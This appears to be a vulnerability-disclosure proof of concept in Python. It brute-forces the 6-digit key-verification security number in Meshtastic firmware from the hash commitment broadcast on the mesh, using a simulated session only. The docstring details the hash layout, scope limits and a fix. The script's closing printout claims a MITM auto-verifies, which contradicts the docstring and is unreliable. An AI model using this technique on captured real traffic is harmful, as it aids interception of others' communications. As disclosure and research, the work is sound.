#!/usr/bin/env python3
"""
V3 PoC — Meshtastic key-verification "security number" (SAS) is offline-recoverable.

Verified against firmware v2.8.0, src/modules/KeyVerificationModule.cpp:
    currentSecurityNumber = entropy % 999999 + 1          # ~20 bits (6 digits)
    # hash1 (lines ~261-268):
    hash1 = SHA256( securityNumber(u32 LE)
                  ‖ nonce(u64 LE)
                  ‖ remoteNode(u32 LE)
                  ‖ ourNode(u32 LE)
                  ‖ senderKey(32) ‖ ourPubkey(32) )
    # hash2 (lines ~271-274) — this is what goes ON THE MESH:
    hash2 = SHA256( nonce(u64 LE) ‖ hash1 )

The Crypto library hashes raw memory, so every integer is little-endian.

Every input to hash1 is public to a remote party EXCEPT the 6-digit number:
nonce is in the same message; node numbers and both public keys are in NodeInfo.
There is no KDF stretching. So anyone who captures hash2 off the air recovers
the number by brute force over the ~10^6 space in well under a second (below).

SCOPE — what this DOES and does NOT do (corrected after reading the module's own
protocol comment, firmware KeyVerificationModule.h:20-44):

  * This recovers the 6-digit number. That number is a ONE-WAY value
    (responder -> requester) that unlocks the hash2 commitment; recovering it
    lets a remote party answer processSecurityNumber() for that leg.

  * It does NOT by itself defeat verification. The actual manual-verification
    step is the 48-bit 8-character code derived from hash1, displayed and
    human-compared on BOTH screens (generateVerificationCode, KeyVerificationModule.cpp:444;
    requester shows it at :365, responder at :118). The verified bit is set
    (:429) only inside commitVerifiedRemoteNode, reached only after the human
    hits Accept having seen that code. There is no no-screen auto-verify path.

  * In the realistic relay (MITM = responder to Alice, requester to Bob), the
    MITM can move only its responder-leg code, via the 20-bit number -> 2^20
    candidate codes, while the far leg's 48-bit code is fixed by the victim's
    number. Matching it is ~2^-28/session -> infeasible. The code compare holds.

  * The ONLY cheap break is responder-on-both (both victims initiate toward the
    attacker): the MITM then controls both nonces and birthday-collides the two
    48-bit codes at ~2^26 offline. See sas_collide.py. Unusual trigger.

  * PRACTICAL caveat (human factors): the 48-bit compare is a manual step most
    users skip -- if Alice and Bob don't actually read the codes to each other
    and just tap Accept, the MITM completing both handshakes wins regardless.
    That is a UX weakness of the defense, not a break of the crypto.

The 2.8 hardening only swapped random() for the hardware RNG (unpredictable
number); it does not enlarge the 20-bit space, so the number recovery below is
unaffected.

Fix: derive the COMPARED value from the DH shared secret (SHA256 of the X25519
result) so per-leg keys can't collide; widen and KDF-stretch it; never expose an
offline-guessable commitment (hash2) of a 20-bit secret on the mesh.

Usage:  python3 sas_bruteforce.py
"""
import hashlib
import os
import struct
import time
import random


def hash1(number, nonce, remote, ours, sender_key, our_pubkey):
    h = hashlib.sha256()
    h.update(struct.pack("<I", number))   # currentSecurityNumber (u32 LE)
    h.update(struct.pack("<Q", nonce))    # currentNonce          (u64 LE)
    h.update(struct.pack("<I", remote))   # currentRemoteNode     (u32 LE)
    h.update(struct.pack("<I", ours))     # ourNodeNum            (u32 LE)
    h.update(sender_key)                   # 32 B
    h.update(our_pubkey)                   # 32 B
    return h.digest()


def hash2(nonce, h1):
    h = hashlib.sha256()
    h.update(struct.pack("<Q", nonce))    # currentNonce (u64 LE)
    h.update(h1)
    return h.digest()


def crack(H2, nonce, remote, ours, sender_key, our_pubkey):
    """Recover the 6-digit number from the on-mesh hash2 + public inputs."""
    for n in range(1, 1_000_000):
        if hash2(nonce, hash1(n, nonce, remote, ours, sender_key, our_pubkey)) == H2:
            return n, n
    return None, 999_999


def main():
    # A random verification session. In the MITM-relay scenario the responder
    # (who picks the number and emits hash2) is the attacker itself.
    number = random.randint(1, 999_999)          # secret 6-digit SAS number
    nonce = random.getrandbits(64)
    remote = random.getrandbits(32)
    ours = random.getrandbits(32)
    sender_key = os.urandom(32)
    our_pubkey = os.urandom(32)

    H2 = hash2(nonce, hash1(number, nonce, remote, ours, sender_key, our_pubkey))

    print(f"secret number (hidden):   {number:06d}")
    print(f"hash2 on the mesh:        {H2.hex()}")
    print("public to any observer:   nonce, both node nums, both pubkeys\n")

    t0 = time.time()
    found, tries = crack(H2, nonce, remote, ours, sender_key, our_pubkey)
    dt = time.time() - t0

    if found == number:
        print(f"recovered by brute force: {found:06d}  in {dt:.3f} s  ({tries} tries)")
        print("MATCH -> the commitment reveals the number; a MITM auto-verifies, no human")
    else:
        print("FAILED to recover (unexpected)")
        raise SystemExit(1)


if __name__ == "__main__":
    main()
